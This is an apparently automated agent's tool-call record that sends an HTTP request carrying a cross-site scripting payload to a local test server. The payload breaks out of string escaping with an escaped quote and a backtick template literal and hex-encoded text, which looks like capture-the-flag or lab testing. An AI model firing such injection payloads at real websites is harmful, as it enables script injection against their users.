# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect alert(`XSS`) to produce 'XSS' string after string escape breakout","directly_call_identifier":"backtick_template_literal_xss","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"alert","method":"GET","query-params":"name=\\\\\\\";alert(\\\\`\\\\x58\\\\x53\\\\x53\\\\`)\\/\\/","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32778/page"}}
```

